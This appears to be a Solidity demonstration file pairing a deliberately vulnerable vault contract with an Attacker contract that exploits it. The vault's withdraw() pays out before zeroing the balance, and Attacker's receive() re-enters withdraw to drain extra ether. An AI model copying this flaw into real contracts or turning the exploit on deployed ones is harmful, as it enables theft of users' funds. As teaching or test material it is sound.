// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

contract ReentrancyVault {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "no balance");
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");
        balances[msg.sender] = 0;
    }
}

contract Attacker {
    ReentrancyVault public vault;
    uint256 public constant MAX_DEPTH = 5;
    uint256 private depth;

    constructor(ReentrancyVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    function collect() external {
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok, "collect failed");
    }

    receive() external payable {
        if (depth < MAX_DEPTH && address(vault).balance >= msg.value) {
            depth++;
            vault.withdraw();
        }
    }
}
